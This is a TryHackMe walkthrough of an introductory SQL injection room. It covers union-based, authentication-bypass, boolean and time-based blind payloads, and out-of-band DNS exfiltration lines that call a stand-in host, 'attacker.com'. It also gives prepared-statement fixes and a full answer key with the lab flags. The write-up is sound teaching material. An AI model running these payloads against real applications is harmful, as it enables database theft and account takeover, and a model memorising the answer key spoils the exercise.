# SQL Injection Introduction

![98 SQL Injection Introduction](../assets/sqlinjectionintroduction.jpg)

- **Room:** https://tryhackme.com/room/sqlinjectionintroduction
- **Difficulty:** Easy
- **Duration:** 60 min
- **Type:** Walkthrough — SQL injection theory plus a four-level practical lab (Union-based, authentication bypass, Boolean-based blind, time-based blind)
- **Creator:** Not stated on the room page
- **Official description:** "Learn how to detect and exploit SQL Injection vulnerabilities."

## Learning objectives

- Understand how SQL Injection vulnerabilities arise in web applications.
- Identify and detect potential SQL Injection points.
- Exploit In-Band SQL Injection (Error-Based and Union-Based).
- Exploit Blind SQL Injection (Authentication Bypass, Boolean-Based, and Time-Based).
- Understand Out-of-Band SQL Injection techniques.
- Apply remediation strategies to prevent SQL Injection.

The room frames SQLi under OWASP A05:2025 - Injection, assumes the Database SQL Basics prerequisite (`SELECT`, `FROM`, `WHERE`, `ORDER BY`), and uses MySQL syntax throughout, with some MSSQL examples for Out-of-Band SQLi.

## Tools used

The room's mock browser with a live SQL Query box and results/answer box (or `http://MACHINE_IP/level1` over VPN), MySQL syntax (`UNION`, `database()`, `group_concat()`, `information_schema`, `SLEEP()`), and — for the Out-of-Band theory — Burp Collaborator or Interactsh as callback receivers. SQLmap is mentioned only as what would normally automate blind enumeration in a real engagement; the room teaches manual extraction.

## Diagrams

### Pick the extraction channel by the feedback you get

```mermaid
flowchart TD
    A[Injectable input found] --> B{What feedback?}
    B -->|Data or errors rendered| C[In-Band<br/>Union-Based / Error-Based]
    B -->|True / false difference| D[Boolean-Based Blind]
    B -->|Identical response| E[Time-Based Blind<br/>SLEEP]
    B -->|No direct feedback,<br/>outbound allowed| F[Out-of-Band<br/>DNS exfiltration]
```

*Diagram: the technique follows from what the application reveals. Diagram created for this writeup.*

### Union-based enumeration, step by step

```mermaid
flowchart LR
    A[Find column count<br/>UNION SELECT 1,2,3] --> B[Find displayed column]
    B --> C[database]
    C --> D[information_schema.tables]
    D --> E[information_schema.columns]
    E --> F[Extract rows<br/>group_concat]
```

*Diagram: each step's output feeds the next query. Diagram created for this writeup.*

## Methodology

Only test applications you are authorised to test. Everything below stays inside the room's lab.

### 1. Introduction

SQL injection happens when user input is concatenated into a query and parsed as code instead of bound as data.

**Answer — "I am ready to learn about SQL Injection!": No answer needed — checkbox.**

### 2. SQL Essentials for Injection

Building blocks: comments (`-- ` with a trailing space, `#`, `/* */` in MySQL); `UNION` combines two `SELECT` result sets, which must return the same number of columns; `LIKE` wildcards (`%` any sequence, `_` exactly one character); `LIMIT offset, count`; `group_concat()` aggregates rows into one string; `CONCAT()` joins values; and `information_schema` holds metadata about databases, tables (`information_schema.tables`), and columns (`information_schema.columns`).

**Answers: `UNION`; `information_schema`.**

### 3. What is SQL Injection?

Test inputs that reach the database: URL parameters, login/search/comment fields, cookies, and HTTP headers. First probes:

```text
'
"
;--
OR 1=1
```

A database error after a single quote `'` suggests unsanitised input reaches SQL. When results return directly in the web page, the injection is **In-Band**.

**Answers: `'`; `In-Band`.**

### 4. In-Band SQL Injection

Two subtypes: **Error-Based**, which extracts information through database error messages, and Union-Based, which appends a second `SELECT` whose rows render in the page. The MySQL function that returns the current database name is `database()`.

**Answers: `Error-Based`; `database()`.**

### 5. Blind SQL Injection: Authentication Bypass

If the login query can be made to return any row, the application logs you in — no password needed. The classic always-true condition is `1=1`, combined with a comment to cut off the password check (practised in Level 2 below).

**Answer: `1=1`.**

### 6. Blind SQL Injection: Boolean and Time-Based

When only a true/false difference is visible, infer data one yes/no answer at a time, usually character by character with `LIKE`. When even that is invisible, use timing: MySQL's `SLEEP` function (written `SLEEP()` in queries) delays the response only when the injected condition is true. MSSQL's equivalent is `WAITFOR DELAY '0:0:5'`.

**Answer: `SLEEP`.**

### 7. Out-of-Band SQL Injection

With no direct feedback, make the database server call out to you. The usual protocol is **DNS**: data is encoded into a subdomain of an attacker-controlled domain. MySQL example taught in the room:

```sql
SELECT LOAD_FILE(CONCAT('\\\\', (SELECT database()), '.attacker.com\\share'));
```

In MSSQL, the stored procedure `xp_dirtree` can trigger DNS lookups:

```sql
EXEC master..xp_dirtree '\\attacker.com\share';
EXEC xp_cmdshell 'nslookup data.attacker.com';
```

Receivers: Burp Collaborator, Interactsh, or a custom DNS/HTTP listener. Limits: the database server needs outbound network access, payloads are engine-specific, DNS labels cap at 63 characters, and it is slower and flakier than direct extraction. The practical lab has no Out-of-Band level.

**Answers: `DNS`; `xp_dirtree`.**

### 8. Remediation and Prevention

The primary defence is **Prepared Statements** (parameterised queries), which separate query structure from user-supplied values:

```php
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ?");
$stmt->execute([$_POST['username']]);
$result = $stmt->fetchAll();
```

```python
cursor.execute("SELECT * FROM users WHERE username = %s", (username,))
```

Supporting controls: allowlist input validation, least-privilege database accounts (never connect as `root` or `sa`), a WAF as an extra layer only, and escaping only as a fragile last resort. Blocklisting alone is brittle.

**Answer: `Prepared Statements`.**

### 9. Practical: SQL Injection

Start the machine from Task 9 and open the lab (split-screen, or `http://MACHINE_IP/level1` over VPN). Levels are sequential; each flag appears when you move to the next level. If a 502 appears, wait and refresh.

#### Level 1 — Union-Based (In-Band)

Mock URL `https://website.thm/article?id=1`, query shape `select * from article where id =`. Find the column count:

```text
1 UNION SELECT 1
1 UNION SELECT 1,2
1 UNION SELECT 1,2,3
```

Three columns. Make the injected output visible (column 3 renders in the content area), then enumerate:

```text
0 UNION SELECT 1,2,3
0 UNION SELECT 1,2,database()
0 UNION SELECT 1,2,group_concat(table_name) FROM information_schema.tables WHERE table_schema = 'sqli_one'
0 UNION SELECT 1,2,group_concat(column_name) FROM information_schema.columns WHERE table_name = 'staff_users'
0 UNION SELECT 1,2,group_concat(username,':',password SEPARATOR '<br>') FROM staff_users
```

Database `sqli_one`, table `staff_users`, columns `id`, `username`, `password`. Enter **Martin's** password in the Answer box (not the admin password) and click Check Password. Martin's exact password is read from the extraction output in the lab — Verify in lab with the payload above.

**Flag: `THM{SQL_INJECTION_3840}`.**

#### Level 2 — Authentication Bypass

Mock URL `https://website.thm/login`, query shape `select * from users where username='' and password='' LIMIT 1;`. In the Username field, with anything in Password:

```text
' OR 1=1;--
```

`username=''` matches nobody, `OR 1=1` makes the `WHERE` clause always true, and `;--` comments out the password check. The app sees returned rows and logs you in as the first user. Variants taught: `' OR 1=1#`, `" OR 1=1--`, `admin'--`.

**Flag: `THM{SQL_INJECTION_9581}`.**

#### Level 3 — Boolean-Based Blind

Mock checkuser URL `https://website.thm/checkuser?username=admin` answers `{"taken":true}` or `{"taken":false}`; query shape `select * from users where username = '%username%' LIMIT 1;`. Confirm injection, then infer character by character with `LIKE`:

```text
admin123' UNION SELECT 1,2,3 where database() like '%';--
admin123' UNION SELECT 1,2,3 where database() like 's%';--
admin123' UNION SELECT 1,2,3 where database() like 'sq%';--
```

Database `sqli_three`. The same pattern against `information_schema.tables` and `information_schema.columns` finds table `users` with `username` and `password` columns; extracting with `username like 'a%'` and `password like '3%'` gives `admin` / `3845`. Log in with those credentials.

**Flag: `THM{SQL_INJECTION_1093}`.**

#### Level 4 — Time-Based Blind

The injection point is the **Referrer** HTTP header; the visible response is identical either way, so only response time differs. Find the column count:

```text
admin123' UNION SELECT SLEEP(5);--
admin123' UNION SELECT SLEEP(5),2;--
```

The second payload delays, proving 2 columns. Enumerate by delay:

```text
admin123' UNION SELECT SLEEP(5),2 where database() like 's%';--
admin123' UNION SELECT SLEEP(5),2 where database() like 'sqli_four';--
admin123' UNION SELECT SLEEP(5),2 FROM information_schema.tables WHERE table_schema = 'sqli_four' and table_name like 'u%';--
admin123' UNION SELECT SLEEP(3),2 from users where username='admin' and password like '4%';--
```

Database `sqli_four`, table `users`, admin password `4961` (continue `49%`, `496%`, `4961%`, then `4961` with no wildcard). Log in with `admin` / `4961`. Timing caveat: network latency can imitate `SLEEP()`, so use longer delays (5–10 seconds) and repeat checks.

**Flag: `THM{SQL_INJECTION_MASTER}`.**

### 10. Conclusion

Recap: detection probes, In-Band extraction, blind inference by boolean and timing, Out-of-Band callbacks, and prepared statements as the fix.

**Answer — "I have completed the SQL Injection room!": No answer needed — checkbox.**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | I am ready to learn about SQL Injection! | No answer needed — checkbox |
| 2 | What SQL statement combines results from two `SELECT` queries into one result set? | `UNION` |
| 2 | What built-in database contains metadata about all other databases, tables, and columns in MySQL? | `information_schema` |
| 3 | What character is commonly used as a first test when probing for SQL Injection? | `'` |
| 3 | What type of SQL Injection returns results directly in the web page? | `In-Band` |
| 4 | What subtype of In-Band SQLi relies on database error messages to extract information? | `Error-Based` |
| 4 | What SQL function returns the name of the current database in MySQL? | `database()` |
| 5 | What boolean condition is commonly injected to make a `WHERE` clause always evaluate to true? | `1=1` |
| 6 | What MySQL function causes a deliberate time delay in a query's response? | `SLEEP` |
| 7 | What protocol beginning with D is commonly used to exfiltrate data in Out-of-Band SQLi? | `DNS` |
| 7 | What MSSQL stored procedure can be used to trigger DNS lookups for data exfiltration? | `xp_dirtree` |
| 8 | What is the primary and most effective defence against SQL Injection? | `Prepared Statements` |
| 9 | What is the flag after completing Level 1? | `THM{SQL_INJECTION_3840}` |
| 9 | What is the flag after completing Level 2? | `THM{SQL_INJECTION_9581}` |
| 9 | What is the flag after completing Level 3? | `THM{SQL_INJECTION_1093}` |
| 9 | What is the flag after completing Level 4? | `THM{SQL_INJECTION_MASTER}` |
| 10 | I have completed the SQL Injection room! | No answer needed — checkbox |

Note: 17 entries (10 tasks) — 2 no-answer checkboxes and 15 scored answers, including all four level flags. Verification: slug `sqlinjectionintroduction`, Easy, 60 min verified against Bharat's completed-list card; question wording follows the official room and answers agree across public walkthroughs. This is the newer Introduction room — not the older SQL Injection room (`sqlinjectionlm`) or SQL Injection Lab (`sqlilab`), which some walkthroughs link by mistake. Preserve capitalisation/hyphenation for `In-Band`, `Error-Based`, and `Prepared Statements`; Task 6's answer is `SLEEP` (the function is written `SLEEP()` in queries). Level 1's accepted credential is Martin's password, read from the extraction output in the lab; Levels 3 and 4 use `admin` / `3845` and `admin` / `4961` as stated in the room. Creator is not stated on the room page, so none is claimed.

## Key takeaways

- **SQLi is code/data confusion.** Input concatenated into a query gets parsed as code; prepared statements bind it as data and fix the root cause.
- **Choose the channel by feedback.** Rendered data/errors = In-Band; true/false difference = Boolean-based; identical response = time-based; outbound callback = Out-of-Band.
- **Union extraction is a pipeline.** Column count → displayed column → `database()` → tables → columns → rows with `group_concat`.
- **Blind extraction is inference.** One yes/no answer at a time, character by character with `LIKE` — or with `SLEEP` delays when nothing is visible.
- **Authentication bypass needs only one returned row.** `' OR 1=1;--` removes the password check entirely.
- **Headers and cookies are inputs too.** Level 4's injection point was the Referrer header.
- **Defence in depth:** prepared statements first, then allowlist validation, least-privilege database accounts, and a WAF as an extra layer — never blocklisting alone.

## Sources

- Official room: https://tryhackme.com/room/sqlinjectionintroduction
